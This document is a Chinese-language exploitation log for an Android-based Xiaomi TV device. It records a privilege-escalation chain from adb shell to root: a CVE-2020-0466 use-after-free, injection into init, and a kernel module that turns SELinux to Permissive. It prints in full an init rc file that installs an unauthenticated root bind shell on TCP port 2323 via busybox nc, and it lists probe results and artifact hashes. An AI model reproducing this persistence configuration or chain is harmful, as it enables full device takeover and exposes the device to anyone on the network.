# CVE-2020-0466 → 内核模块 → SELinux Permissive → 持久 root shell (2026-12-21 凌晨)

状态：**闭环完成**。从 adb shell（uid 2000）到内核模块执行，再落成开机自持久（Permissive + 自动 adb + tcp 2323 uid0 shell），全部实测并在重启后验证。

## 1. 总链（已全部实测）

```
① adb shell(uid2000) → CVE-2020-0466 epoll UAF → 全控 list_del 双写
   → 假 security_hook_list 挂 ptrace_access_check（返回 0）
② PTRACE_SEIZE/INTERRUPT init → 只改 PC 注入 /init cave → PTRACE_SYSCALL 停点
   → 恢复 → DETACH → init 域（uid0, CapEff 0x3fffffffff）任意代码执行
③ init 域 payload → 自造 ext4 镜像（inode xattr=u:object_r:vendor_file:s0）
   → LOOP_SET_FD → mount /metadata → open → finit_module
④ lcs_perm.ko → __symbol_get("kallsyms_lookup_name") → "selinux_enforcing" → 0
   → SELinux Permissive
⑤ 同 payload fork 出 sh 脚本（root/permissive）→ 写 /vendor：
   /vendor/lib/modules/lcs_perm.ko
   /vendor/etc/init/lcs_perm.rc（early-init insmod + lcs_root + lcs_adb）
   /vendor/bin/lcs_adb.sh
   + setxattr vendor_file，remount ro
⑥ 重启验证：5555 adb 自动开（lcs_adb）；tcp 2323 是 uid=0 context=u:r:su:s0 shell
```

## 2. 逐发结果（probe63 → probe70）

| probe | payload | 结果 |
|---|---|---|
| 63 | recon64（loop/ext4/finit lcs_test） | run4 hit；`loop=0 setfd=0 mount=0 xattr=26 [u:object_r:vendor_file:s0] kofd=14 finit_module=-22`（-EINVAL=模块 init 已执行自卸） |
| 64 | recon65（lcs_res, 驻留） | run5 hit；`finit_module=0`；`/proc/modules` 首行 `lcs_res 16384 0 - Live 0x00000000 (O)` |
| 65 | recon66（lcs_perm + 读 enforce） | run6 hit；`finit_module=0`；`getenforce`=Permissive；`/sys/fs/selinux/enforce`=0；dmesg `LCS-PERM: enforce old=1` |
| 66 | recon67（+fork→persist.sh） | run4 hit；persist.log：/vendor 装 rc+ko（chcon vendor_file）、`ro.debuggable=0→1`、`settings put` 失败（工具名）|
| 67 | recon68（persist2.sh） | run1 hit；建 `/system/xbin/lcs_su` 4755 root:root system_file；**从 adb shell/system_app 跑仍是 2000/1000**（no_new_privs 拦 setuid） |
| 68 | recon69（persist3.sh：rc 里 nc 服务 + on property:sys.boot_completed=1 start） | run1 hit；重启后 5555/2323 都没起 → 服务没启动 |
| 69 | recon70（persist4.sh：两服务加 class core，lcs_adb 循环 put） | hit；重启后仍没起 → 仍不启动 |
| 70 | recon71（persist5.sh：两服务加 **seclabel u:r:su:s0**） | hit → persist5.log 写入 → **重启后 5555 open + 2323 open**，`id`=uid=0(root) context=u:r:su:s0，`getenforce`=Permissive |

### 关键坑（沟通思考）

- **init 启服务的硬门槛**：可执行文件的 SELinux 标签若没有「从 init 到某域」的转换，init 直接拒启，报
  `File ... (labeled ...) has incorrect label or no domain transition from ... to another SELinux domain defined`
  （从 `/init` 二进制确认的字符串）。vendor rc 的服务必须显式 `seclabel u:r:<域>:s0`（device 上 tee_supplicant 同理）。
  加 `class core` 或 `on property:` 触发都没用，直到补 seclabel 才通。
- **setuid 不可用**：adb shell（adbd 子进程）与 zygote app 进程都带 `PR_SET_NO_NEW_PRIVS`（kernel 4.9 的
  /proc/pid/status 不显示该字段）；`/system/xbin/lcs_su`（4755 root，/ 无 nosuid）仍是 uid2000/1000。
- **adb root 不生效**：`ro.debuggable=1` 且 `service.adb.root=1`，`adb root` 回 "restarting adbd as root" 并重启
  adbd（新 pid），但 `/proc/<pid>/status` Uid 仍 2000 → 这颗小米 adbd 没按 AOSP9 逻辑保留 root（未深究）。
- **adb 每次开机被关**：com.xiaomi.mitv.settings 开机 `SettingsUtil.setSettingsValue(adb_enabled,0)`
  （logcat 06:58:04.451 pid 3781），早于其 `checkInitSettings`（06:58:04.545）→ 写 0 的是另一条路径，
  不是 checkInitSettings；`ro.debuggable=1` 挡不住。
- **lo 路的继承**：persist2/3/4/5 都在 persist 之后即时 `cmd settings put global adb_enabled 1` 成功（rc=0）→
  证明 rc 服务里同样能设置；最终用 class core 的 oneshot 脚本循环 set。
- `on property:sys.boot_completed=1` 的 action 在 vendor rc 里没生效（没能 `start lcs_adb`），原因未深究，
  改用 class core 自动起。
- `ctl.start` 从 adb shell setprop 被拒（SELinux/property_service 限制）。

## 3. 最终设备状态（重启后实测，2026-12-21 07:20）

- `getprop ro.debuggable` = 1（持久）
- `getenforce` = Permissive；`/proc/modules` 有 `lcs_perm`（early-init insmod）
- `ss`：5555 自动 open（未手动开 adb），2323 open
- tcp 2323 上：`id` → `uid=0(root) gid=0(root) groups=0(root) context=u:r:su:s0`
- 文件：
  - `/vendor/lib/modules/lcs_perm.ko` 67464 B md5 464a7c73c1f0379b58e00d5f62cc0fa2（label vendor_file）
  - `/vendor/etc/init/lcs_perm.rc` 269 B（label vendor_file）
  - `/vendor/bin/lcs_adb.sh` 119 B（label vendor_file）
  - `/system/xbin/lcs_su`（setuid 实验残留，无效，可删）
- `/vendor/etc/init/lcs_perm.rc` 内容：

```
on early-init
    insmod /vendor/lib/modules/lcs_perm.ko

service lcs_root /vendor/xbin/busybox nc -ll -p 2323 -e /system/bin/sh
    class core
    user root
    group root
    seclabel u:r:su:s0

service lcs_adb /vendor/bin/lcs_adb.sh
    class core
    oneshot
    user root
    group root
    seclabel u:r:su:s0
```

- `/vendor/bin/lcs_adb.sh`：循环 24 次、每 6s `cmd settings put global adb_enabled 1`

## 4. 遗留 / 风险

- 2323 是**无认证** root shell（局域网可连）；要关删 rc 的 lcs_root 段并重启。
- `lcs_adb` 只循环 144s（够盖 settings app 的开机写入）；若以后有别的路径再关 adb 需重跑或改 rc。
- `/vendor` 已改（无 dm-verity，无 OTA 顾虑；刷机目前也不可用）。
- `ro.debuggable=1` 与 `/system/xbin/lcs_su` 的副作用仍在（无害）。
- 0466 触发仍是概率（约 1/5~1/9），命中后 epmutex 卡死必须重启；持久化落地后不再需要它。

## 5. 工件（离线归档）

| 文件 | md5 |
|---|---|
| lcs_test.ko | c1a664be7cc73487a74a3eba3cc44cd1 |
| lcs_res.ko | 8d1d0b9a264ccf154ce368bf041fbe64 |
| lcs_perm.ko | 464a7c73c1f0379b58e00d5f62cc0fa2 |
| lcs.img | 982957f1d02aa3535a34ee790c2d31d2 |
| lcs_res.img | df8931039b89a805a2460df8e3a71ba7 |
| lcs_perm.img | 7f4a94a4da045c3dfaf6d36b42882753 |
| probe63 | 803333347314416001bb2e8f10d9e43d |
| probe64 | 3781d88a149ad4eb112df81d9981766f |
| probe65 | 91bcc3c3fac5690a3ee47d971b002cad |
| probe66 | 8666e319cc6ccde53488aee4fef4f70a |
| probe67 | f52d2aa278fae229aab4cce5dd1d6ecf |
| probe68 | d0a9ff53f3a8031d68571da1ce328f72 |
| probe69 | 6979b16b70b04036b8b48b5034586bd5 |
| probe70 | 486893813ac3f8bc83fbf8347499dad6 |
| persist.sh → persist5.sh | 47c6193a… / b90d7b29… / e45e4b40… / 8c289ed2… / 59014647… |
| recon64..recon71 | md5 见本地目录 probe/ |
